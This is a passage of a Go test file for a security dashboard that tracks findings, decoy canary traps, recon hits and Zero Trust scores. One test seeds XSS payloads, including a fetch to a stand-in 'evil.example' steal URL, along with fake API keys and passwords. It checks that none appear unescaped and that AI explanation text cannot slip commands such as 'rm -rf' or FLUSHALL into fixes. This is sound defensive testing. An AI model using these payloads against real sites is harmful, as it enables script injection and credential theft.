			t.Errorf("i18n key %q=%q violated copy rules: %v", k, v, err)
		}
	}

	// 2. /api/v1/overview — pinned intrusion, Zero Trust score + Not assessed, Top-5 push findings, +N remaining
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	var overview dashboard.OverviewResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &overview); err != nil {
		t.Fatalf("decode OverviewResponse: %v", err)
	}
	if len(overview.ActiveIntrusions) != 1 {
		t.Fatalf("expected 1 active intrusion (self-test excluded), got %d", len(overview.ActiveIntrusions))
	}
	if overview.ActiveIntrusions[0].Title != "Decoy used · host-02" {
		t.Errorf("unexpected intrusion title: %q", overview.ActiveIntrusions[0].Title)
	}
	if !strings.Contains(overview.ZeroTrust.Summary, "/6") {
		t.Errorf("Zero Trust summary must pair score with /6 coverage: %q", overview.ZeroTrust.Summary)
	}
	if len(overview.ZeroTrust.Laws) != 6 {
		t.Fatalf("expected 6 Zero Trust laws, got %d", len(overview.ZeroTrust.Laws))
	}
	for _, law := range overview.ZeroTrust.Laws {
		if law.SegmentKind == "na" && law.StatusLabel != "Not assessed" {
			t.Errorf("unassessed law %s must use exact 'Not assessed', got %q", law.ID, law.StatusLabel)
		}
		if err := ui.ValidateCopy(law.Summary); err != nil {
			t.Errorf("law %s summary violated copy rules: %v", law.ID, err)
		}
	}
	if len(overview.PushFindings) != 5 || overview.RemainingCount != 2 || overview.RemainingLabel != "+2" {
		t.Errorf("expected Top-5 push findings with +2 remaining, got push=%d rem=%d (%q)",
			len(overview.PushFindings), overview.RemainingCount, overview.RemainingLabel)
	}

	// 3. /api/v1/findings & /api/v1/findings/{id} (by ShortID and full fingerprint)
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/findings?severity=HIGH"))
	var highResp dashboard.FindingsResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &highResp); err != nil {
		t.Fatalf("decode FindingsResponse: %v", err)
	}
	if highResp.Total != 1 || highResp.Findings[0].ShortID != orphan.ShortID() {
		t.Fatalf("expected orphan SSH finding for severity=HIGH, got %+v", highResp)
	}
	if highResp.Findings[0].HistoryLine != "Last login: unknown · history 12 d" {
		t.Errorf("expected history line 'Last login: unknown · history 12 d', got %q", highResp.Findings[0].HistoryLine)
	}

	for _, idLookup := range []string{crit.ShortID(), crit.Fingerprint} {
		rec = httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/findings/"+idLookup))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET /api/v1/findings/%s expected 200, got %d", idLookup, rec.Code)
		}
		var detail dashboard.FindingView
		if err := json.Unmarshal(rec.Body.Bytes(), &detail); err != nil {
			t.Fatalf("decode FindingView: %v", err)
		}
		if detail.ShortID != "7f3e2a91" {
			t.Errorf("unexpected ShortID: %q", detail.ShortID)
		}
	}

	// 4. /api/v1/traps — raw CallbackURL must never appear; defanged hxxps[://] must appear
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/traps"))
	trapsBody := rec.Body.String()
	if strings.Contains(trapsBody, "https://canary.kyuu.example") {
		t.Fatalf("/api/v1/traps leaked clickable raw decoy CallbackURL:\n%s", trapsBody)
	}
	if !strings.Contains(trapsBody, "hxxps[://]canary[.]kyuu[.]example") {
		t.Errorf("/api/v1/traps missing defanged decoy URL:\n%s", trapsBody)
	}

	// 5. /api/v1/recon — excludes self_test and public_scanner_leak, aggregates external hits only
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/recon"))
	var reconResp dashboard.ReconResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &reconResp); err != nil {
		t.Fatalf("decode ReconResponse: %v", err)
	}
	if reconResp.TotalHits != 2 || len(reconResp.Rows) != 2 {
		t.Errorf("expected 2 external recon hits across 2 ASNs (excluding self_test & public_scanner), got hits=%d rows=%d",
			reconResp.TotalHits, len(reconResp.Rows))
	}
	if len(reconResp.Series) != 7 {
		t.Errorf("expected 7-day chart series, got %d points", len(reconResp.Series))
	}

	// 6. Deep-link URL helper for MinimalDetail chat cards (/findings/<shortID>)
	deepURL := dashboard.FindingDetailURL("http://127.0.0.1:8787/", crit)
	if deepURL != "http://127.0.0.1:8787/findings/7f3e2a91" {
		t.Errorf("FindingDetailURL: got %q, want http://127.0.0.1:8787/findings/7f3e2a91", deepURL)
	}

	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/findings/7f3e2a91"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /findings/7f3e2a91 expected 200, got %d", rec.Code)
	}
	if body := rec.Body.String(); !strings.Contains(body, `data-open="7f3e2a91"`) {
		t.Errorf("deep link does not open the alert:\n%s", body)
	}

	// Unknown finding deep link -> 404 that still loads the console
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/findings/deadbeef"))
	if rec.Code != http.StatusNotFound {
		t.Fatalf("GET /findings/deadbeef expected 404, got %d", rec.Code)
	}
	if body := rec.Body.String(); !strings.Contains(body, `data-missing="alert"`) || !strings.Contains(body, `data-open=""`) {
		t.Errorf("404 page:\n%s", body)
	}
}

func TestHomeKeepsAITextApartFromCommands(t *testing.T) {
	st, crit, _ := seedTestStore(t)
	home := getHome(t, dashboard.Config{Store: st, Now: func() time.Time { return fixedNow }})
	for _, a := range home.Alerts {
		if a.ID != crit.ShortID() {
			continue
		}
		if len(a.Commands) == 0 || !strings.HasPrefix(a.Commands[0], "sudo ") {
			t.Errorf("commands = %q", a.Commands)
		}
		if a.AI == "" {
			t.Error("the AI explanation is missing")
		}
		for _, bad := range []string{"```", "`", "inaccurate", "AI-generated", "100%", "guaranteed", "!", "\n"} {
			if strings.Contains(a.AI, bad) {
				t.Errorf("AI text contains %q: %s", bad, a.AI)
			}
		}
		for _, c := range a.Commands {
			if strings.Contains(c, "FLUSHALL") || strings.Contains(c, "rm -rf") {
				t.Errorf("a command from the AI text reached the fix: %s", c)
			}
		}
		return
	}
	t.Fatalf("alert %s is missing from %+v", crit.ShortID(), home.Alerts)
}

func TestXSSPromptInjectionRawSecretPreventionAndHTMLStructure(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close()

	// Seed adversarial finding attempting XSS, javascript: ticket URI, raw secrets, and marketing/exclamation injection.
	malicious := core.Finding{
		ID:          "deadc0de1111222233334444555566667777888899990000aaaabbbbccccdddd",
		Fingerprint: "deadc0de1111222233334444555566667777888899990000aaaabbbbccccdddd",
		RuleID:      "secrets.env_leak",
		Module:      "module-2-secrets",
		Title:       `<script>alert("xss")</script> Exposed key! 100% guaranteed!`,
		Severity:    core.RiskCritical,
		Asset: core.Asset{
			ID:    "host-xss",
			Host:  `host-01"><img src=x onerror=alert(1)>`,
			Scope: core.AssetScopeHost,
		},
		Reachability: core.Reachability{
			Level:  core.ReachPublicVerified,
			Detail: `<svg onload=alert(1)>`,
		},
		Evidence: map[string]any{
			"api_key":      "sk-live-abcdefghijklmnopqrstuvwx123456",
			"aws_key":      "AKIAIOSFODNN7EXAMPLE",
			"github_token": "ghp_1234567890abcdefghijklmnopqrstuv",
			"db_uri":       "postgres://admin:SuperSecretPass999@10.0.0.5:5432/prod",
			"xss_note":     `"><script>fetch('https://evil.example/steal')</script>`,
		},
		AIExplanation: `<img src=x onerror=alert(9)> AKIAIOSFODNN7EXAMPLE Not assessed — requires GitHub Org access!`,
		TicketURL:     "javascript:alert(document.cookie)",
		Status:        core.StatusNew,
		FirstSeenAt:   fixedNow,
		LastSeenAt:    fixedNow,
	}
	if _, err := st.UpsertScanFindings(ctx, []core.Finding{malicious}, fixedNow); err != nil {
		t.Fatalf("UpsertScanFindings: %v", err)
	}

	// Also seed an active intrusion so we verify pinning order and card-intrusion exclusivity.
	if err := st.SaveTrap(ctx, core.IssuedTrap{
		ID:          "trap-1",
		TokenID:     "tok-1",
		PluginID:    "fake_env",
		Tier:        core.TrapTierInternal,
		TargetID:    "host-01",
		Host:        "host-01",
		Location:    "/srv/.env",
		CallbackURL: "https://canary.kyuu.example/t/tok-1",
		Active:      true,
		CreatedAt:   fixedNow,
	}); err != nil {
		t.Fatalf("SaveTrap: %v", err)
	}
	if err := st.RecordTrapEvent(ctx, core.TrapTriggerEvent{
		ID:             "ev-1",
		TrapID:         "trap-1",
		TokenID:        "tok-1",
		Tier:           core.TrapTierInternal,
		Kind:           core.TrapEventIntrusion,
		Host:           "host-01",
		SourceIP:       "198.51.100.99",
		UserAgent:      `Mozilla/5.0 "><script>alert('ua')</script> AKIAIOSFODNN7EXAMPLE!`,
		CredentialUsed: "ghp_1234567890abcdefghijklmnopqrstuv",
		TriggeredAt:    fixedNow,
	}); err != nil {
		t.Fatalf("RecordTrapEvent: %v", err)
	}

	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("NewServer: %v", err)
	}

	endpoints := []string{
		"/",
		"/?view=topology",
		"/?view=findings",
		"/?view=defense",
		"/?view=traps",
		"/?view=recon",
		"/findings/deadc0de",
		"/api/v1/home",
		"/api/v1/overview",
		"/api/v1/topology",
		"/api/v1/findings",
		"/api/v1/findings/deadc0de",
		"/api/v1/defense",
		"/api/v1/traps",
	}

	rawSecretsAndXSS := []string{
		"sk-live-abcdefghijklmnopqrstuvwx123456",
		"AKIAIOSFODNN7EXAMPLE",
		"ghp_1234567890abcdefghijklmnopqrstuv",
		"SuperSecretPass999",
		"javascript:alert",
		`<script>alert`,
		`<script>fetch`,
		`<img src=x`,
		`<svg onload=`,
	}

	for _, ep := range endpoints {
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, ep))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s expected 200, got %d", ep, rec.Code)
		}
		body := rec.Body.String()

		for _, forbidden := range rawSecretsAndXSS {
			if strings.Contains(body, forbidden) {
				t.Errorf("GET %s leaked raw secret or unescaped XSS payload %q", ep, forbidden)
			}
		}

		if strings.HasPrefix(ep, "/api/") {
			continue
		}

		// The shell carries no data and no inline code; the browser draws every page from /api/v1/home.
		for _, bad := range []string{` style="`, "onerror", "onload", "host-01", "198.51.100.99"} {
			if strings.Contains(body, bad) {
				t.Errorf("GET %s contains %q", ep, bad)
			}
		}
		for _, tag := range regexp.MustCompile(`<script[^>]*>`).FindAllString(body, -1) {
			if !strings.Contains(tag, `src="/assets/`) {
				t.Errorf("GET %s has an inline script: %s", ep, tag)
			}
		}
	}
}

func TestShellAppearance(t *testing.T) {
	st, _, _ := seedTestStore(t)
	get := func(cfg dashboard.Config, path string) string {
		t.Helper()
		cfg.Store, cfg.Now = st, func() time.Time { return fixedNow }
		srv, err := dashboard.NewServer(cfg)
		if err != nil {
			t.Fatal(err)
		}
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, path))
		if rec.Code != http.StatusOK {
			t.Fatalf("GET %s = %d", path, rec.Code)
		}
		return rec.Body.String()
	}
	for _, tc := range []struct {
		cfg  dashboard.Config
		path string
		want []string
	}{
		{dashboard.Config{}, "/", []string{`data-theme="light"`, `data-accent="rose"`, `src="/assets/app.js"`, `href="/assets/kyuu-mark.png"`}},
		{dashboard.Config{}, "/?theme=dark&accent=purple&style=tinted", []string{`data-theme="dark"`, `data-accent="purple"`, `data-accent-style="tinted"`}},
		{dashboard.Config{Theme: "dark", Locale: "ja"}, "/", []string{`data-theme="dark"`, `data-locale="ja"`}},
		{dashboard.Config{Theme: "dark", Locale: "ja"}, "/levels", []string{`data-theme="dark"`, `data-locale="ja"`, `src="/assets/levels/main.js"`, `href="/assets/styles.css"`, `href="/assets/levels/levels.css"`}},
	} {
		body := get(tc.cfg, tc.path)
		for _, want := range tc.want {
			if !strings.Contains(body, want) {
				t.Errorf("GET %s is missing %s:\n%s", tc.path, want, body)
			}
		}
	}
}

func TestDashboardDefaultZeroTrustEvaluatorMatchesZTv2AndNormalizesNilScore(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(":memory:")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close()

	// Seed ZT-03 (IdP), ZT-04 (east-west), and ZT-05 (static auth) facts to verify Dashboard defaults to ztv2.
	facts := []core.Fact{
		core.NewFact("idp.okta", "okta", "idp.user", "okta:admin1", map[string]any{
			"provider": "okta", "email": "admin1@acme.example", "privileged": true, "mfa_enabled": true,
		}),
		core.NewFact("ztv2.eastwest_probe", "edge-1", "zt04.eastwest_probe", "p1", map[string]any{
			"source_node": "edge-1", "target_host": "10.0.1.10", "target_port": 5432, "reachable": false,
		}),
		core.NewFact("ztv2.static_auth", "repo-1", "zt05.auth_policy", "pol1", map[string]any{
			"config_path": "/srv/app/config.yaml", "line": 4, "policy_kind": "jwt_lifecycle",
			"subject_name": "jwt_ttl", "expiry_enabled": true, "rate_limit_enabled": true,
		}),
	}
	if _, err := st.UpsertFacts(ctx, facts); err != nil {
		t.Fatalf("UpsertFacts: %v", err)
	}

	srv, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
	})
	if err != nil {
		t.Fatalf("dashboard.NewServer: %v", err)
	}

	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/overview status=%d body=%s", rec.Code, rec.Body.String())
	}
	var overview dashboard.OverviewResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &overview); err != nil {
		t.Fatalf("decode overview: %v", err)
	}
	if overview.ZeroTrust.Summary != "100/100 · 3/6" {
		t.Fatalf("Dashboard default ZeroTrust = %q, want \"100/100 · 3/6\" (laws=%+v)", overview.ZeroTrust.Summary, overview.ZeroTrust.Laws)
	}

	// Verify custom evaluator returning nil Score on an assessed law is normalized so SSR never renders N/A.
	srvNilScore, err := dashboard.NewServer(dashboard.Config{
		Store: st,
		Now:   func() time.Time { return fixedNow },
		ZeroTrustEvaluator: func(_ core.EvalContext, _ []core.Finding) core.ZeroTrustScore {
			return core.ZeroTrustScore{
				Score:         100,
				HasScore:      true,
				AssessedCount: 1,
				TotalLaws:     6,
				Laws: []core.ZeroTrustLawAssessment{
					{ID: core.LawZT01, Status: core.ZTPass, Score: nil, Summary: "Clean"},
				},
			}
		},
	})
	if err != nil {
		t.Fatalf("dashboard.NewServer(custom): %v", err)
	}
	rec2 := httptest.NewRecorder()
	srvNilScore.ServeHTTP(rec2, newLoopbackRequest(http.MethodGet, "/api/v1/overview"))
	var ov2 dashboard.OverviewResponse
	if err := json.Unmarshal(rec2.Body.Bytes(), &ov2); err != nil {
		t.Fatalf("decode ov2: %v", err)
	}
	if ov2.ZeroTrust.Laws[0].Score == nil || *ov2.ZeroTrust.Laws[0].Score != 100 {
		t.Fatalf("Dashboard failed to normalize nil Score on assessed ZT-01: %+v", ov2.ZeroTrust.Laws[0])
	}
}
